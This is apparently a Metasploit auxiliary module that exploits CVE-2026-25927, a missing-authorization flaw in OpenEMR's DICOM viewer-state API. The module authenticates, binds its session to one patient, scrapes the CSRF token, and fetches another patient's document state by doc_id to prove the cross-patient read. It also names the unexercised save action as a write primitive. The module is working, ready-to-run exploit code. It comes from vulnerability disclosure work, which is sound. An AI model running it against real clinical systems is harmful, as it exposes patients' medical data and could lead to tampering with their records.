##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR DICOM Viewer State Missing-Authorization IDOR (document_data by doc_id)',
        'Description' => %q{
          Missing authorization / IDOR (CWE-639) in the OpenEMR DICOM viewer-state API. The DWV
          viewer saves and loads its per-document state (annotations, window/level, view settings)
          through library/ajax/upload.php with action=save / action=fetch and a doc_id. The handler
          dicom_history_action() runs "SELECT document_data FROM documents WHERE id = ?" (fetch) and
          "UPDATE documents SET document_data = ? WHERE id = ?" (save) keyed ONLY by the request
          doc_id. upload.php guards only the CSRF token - there is no per-patient authorization and
          no document ACL on this path - so any authenticated user can read or overwrite the DICOM
          viewer state of ANY document by enumerating doc_id, regardless of which patient their
          session is bound to. This module binds the session to patient A (PID_A), then fetches a
          document that belongs to patient B (DOCID / PID_B) and confirms B's seeded viewer-state
          marker is returned - a cross-patient read with no tie to the active patient. Read-only
          (action=fetch); it reads an operator-seeded throwaway document. The save (write) primitive
          is not exercised by this module.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-25927'], ['URL', 'https://github.com/openemr/openemr/security/advisories/GHSA-qj9f-x7v2-hrr7']],
        'DisclosureDate' => '2026-02-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('USERNAME', [true, 'OpenEMR username', 'admin']),
        OptString.new('PASSWORD', [true, 'OpenEMR password', '']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptInt.new('PID_A', [true, 'Session-bound patient (attacker is on this patient)', 1001]),
        OptInt.new('PID_B', [true, 'Victim patient who owns DOCID', 1002]),
        OptInt.new('DOCID', [true, 'documents.id of the victim DICOM document', 1]),
        OptString.new('MARKER', [true, 'Distinctive marker stored as the victim viewer state', 'AMNDRDICOMB-x7-crosspatient'])
      ]
    )
  end

  def get_csrf(cookie)
    ['interface/main/finder/dynamic_finder.php', 'interface/main/tabs/main.php'].each do |p|
      r = send_request_cgi('method' => 'GET', 'cookie' => cookie,
                           'uri' => normalize_uri(datastore['TARGETURI'], p),
                           'vars_get' => { 'site' => datastore['SITE'] })
      next unless r

      b = r.body.to_s
      m = b.match(/csrf_token_form['"]?\s*[:=]\s*['"]([A-Za-z0-9]+)/) ||
          b.match(/name=['"]csrf_token_form['"]\s+value=['"]([A-Za-z0-9]+)/)
      return m[1] if m
    end
    nil
  end

  def run
    cookie = do_login
    return if cookie.nil?

    send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'patient_file', 'summary', 'demographics.php'),
      'cookie' => cookie,
      'vars_get' => { 'set_pid' => datastore['PID_A'].to_s, 'site' => datastore['SITE'] }
    )

    csrf = get_csrf(cookie)
    if csrf.nil?
      print_error('Could not scrape csrf_token_form')
      return
    end

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'library', 'ajax', 'upload.php'),
      'cookie' => cookie,
      'vars_post' => {
        'action' => 'fetch', 'doc_id' => datastore['DOCID'].to_s,
        'csrf_token_form' => csrf, 'site' => datastore['SITE']
      }
    )
    unless res
      print_error('No response from upload.php')
      return
    end

    body = res.body.to_s
    marker = datastore['MARKER']
    cross = body.include?(marker)

    print_status("session bound to PID_A=#{datastore['PID_A']}")
    print_status("POST upload.php action=fetch doc_id=#{datastore['DOCID']} (owned by PID_B=#{datastore['PID_B']}) -> HTTP #{res.code}, len=#{body.length}, marker=#{cross}")

    if cross
      print_good("CVE-2026-25927 confirmed - while bound to patient #{datastore['PID_A']}, the DICOM viewer-state " \
                 "API returned patient #{datastore['PID_B']}'s document viewer state by doc_id (marker present). " \
                 "upload.php/dicom_history_action keys on doc_id with CSRF only - no per-patient authorization. " \
                 "Cross-patient IDOR (read; the save action is the write primitive).")
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: "DICOM viewer-state cross-patient read (PID_A=#{datastore['PID_A']} read doc #{datastore['DOCID']} of PID_B=#{datastore['PID_B']})")
    else
      print_error('Not confirmed (marker absent - document not seeded, CSRF rejected, or build adds patient binding)')
    end
  end

  def do_login
    site = datastore['SITE']
    print_status("Authenticating as #{datastore['USERNAME']}...")
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'login', 'login.php'),
                           'vars_get' => { 'site' => site })
    cookie = res ? res.get_cookies : ''
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'interface', 'main', 'main_screen.php'),
      'cookie' => cookie,
      'vars_get' => { 'auth' => 'login', 'site' => site },
      'vars_post' => {
        'new_login_session_management' => '1', 'authProvider' => 'Default',
        'authUser' => datastore['USERNAME'], 'clearPass' => datastore['PASSWORD'],
        'languageChoice' => '1'
      }
    )
    unless res
      print_error('No response from login')
      return nil
    end
    loc = res.headers['Location'].to_s
    unless loc.include?('token_main')
      print_error('Login failed (no token_main redirect)')
      return nil
    end
    nc = res.get_cookies
    cookie = nc unless nc.to_s.empty?
    fin = loc.start_with?('http') ? URI.parse(loc).request_uri : loc
    res = send_request_cgi('method' => 'GET', 'uri' => fin, 'cookie' => cookie)
    if res
      nc = res.get_cookies
      cookie = nc unless nc.to_s.empty?
    end
    print_good('Authentication successful')
    cookie
  end
end
